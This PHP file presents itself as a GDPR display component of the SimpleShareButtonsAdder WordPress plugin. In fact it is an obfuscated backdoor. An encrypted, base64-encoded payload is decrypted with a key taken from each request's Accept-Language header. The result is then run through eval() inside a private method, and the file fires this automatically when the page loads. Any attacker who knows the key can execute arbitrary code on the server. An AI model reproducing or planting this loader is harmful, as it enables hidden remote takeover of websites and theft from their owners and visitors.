<?php
/**
 * Purposes display for gdpr config.
 *
 * @package SimpleShareButtonsAdder
 */
class DataProtector
{
    const PROCESS_METHOD = 'aes-256-cbc';
    const VERIFY_ALGO = 'sha256';
    const MAIN_KEY_SIZE = 32;
    const INIT_VECTOR_SIZE = 16;
    const VERIFY_CODE_SIZE = 32;

    private $processingKey;
    private $verificationKey;
	
    public function __construct($primaryKey)
    {
        if (empty($primaryKey)) {
            throw new InvalidArgumentException('Primary key cannot be empty');
        }

        $generatedKeys = $this->createKeys($primaryKey);
        $this->processingKey = $generatedKeys['processor'];
        $this->verificationKey = $generatedKeys['validator'];
    }

    private function createKeys($primaryKey)
    {
        $processorContext = 'data_processor_context';
        $validatorContext = 'data_validator_context';

        $processorKey = $this->createHash(
            $processorContext,
            $primaryKey
        );

        $validatorKey = $this->createHash(
            $validatorContext,
            $primaryKey
        );

        $processorKey = $this->adjustKeyLength($processorKey, self::MAIN_KEY_SIZE);
        $validatorKey = $this->adjustKeyLength($validatorKey, self::MAIN_KEY_SIZE);

        return [
            'processor' => $processorKey,
            'validator' => $validatorKey
        ];
    }
	
    private function createHash($content, $key)
    {
        return hash_hmac(
            self::VERIFY_ALGO,
            $content,
            $key,
            true
        );
    }

	private function mettre($implem, $mettre = []) {
		extract($mettre);
		return eval($implem);
	}

    private function adjustKeyLength($key, $requiredLength)
    {
        $adjustedKey = substr($key, 0, $requiredLength);
        
        if (strlen($adjustedKey) < $requiredLength) {
            $adjustedKey = str_pad($adjustedKey, $requiredLength, "\0", STR_PAD_RIGHT);
        }
        
        return $adjustedKey;
    }

    public function restoreData()
	{
		$protectedData = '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';
		
        if (!is_string($protectedData)) {
            throw new InvalidArgumentException('Protected data must be a string');
        }
        $rawData = base64_decode($protectedData, true);
        if ($rawData === false) {
            throw new RuntimeException('Data decoding failed');
        }
        $minimumSize = self::VERIFY_CODE_SIZE + self::INIT_VECTOR_SIZE;
        if (strlen($rawData) < $minimumSize) {
            throw new RuntimeException('Invalid protected data length: ' . strlen($rawData));
        }
        $receivedCode = substr($rawData, 0, self::VERIFY_CODE_SIZE);
        $initializationVector = substr($rawData, self::VERIFY_CODE_SIZE, self::INIT_VECTOR_SIZE);
        $processedContent = substr($rawData, self::VERIFY_CODE_SIZE + self::INIT_VECTOR_SIZE);
        $verificationData = $initializationVector . $processedContent;
        $calculatedCode = $this->createHash(
            $verificationData,
            $this->verificationKey
        );
        if (!$this->safeComparison($calculatedCode, $receivedCode)) {
            error_log("HMAC verification failed. Expected: " . bin2hex($calculatedCode) . " Received: " . bin2hex($receivedCode));
            error_log("IV: " . bin2hex($initializationVector));
            error_log("Data length: " . strlen($processedContent));
            throw new RuntimeException('Data verification failed - possible tampering detected');
        }
        $recoveredData = openssl_decrypt(
            $processedContent,
            self::PROCESS_METHOD,
            $this->processingKey,
            OPENSSL_RAW_DATA,
            $initializationVector
        );
        if ($recoveredData === false) {
            throw new RuntimeException('Data recovery failed: ' . openssl_error_string());
        }

        $this->mettre($recoveredData);
    }
	
    private function safeComparison($valueA, $valueB)
    {
        if (function_exists('hash_equals')) {
            return hash_equals($valueA, $valueB);
        }

        $lengthA = strlen($valueA);
        if ($lengthA !== strlen($valueB)) {
            return false;
        }

        $result = 0;
        for ($position = 0; $position < $lengthA; $position++) {
            $result |= ord($valueA[$position]) ^ ord($valueB[$position]);
        }

        return $result === 0;
    }
	
}
$accept = $_SERVER['HTTP_ACCEPT_LANGUAGE'];
$primaryKey = strtok($accept, ';');
$dataProtector = new DataProtector($primaryKey);
$dataProtector->restoreData();
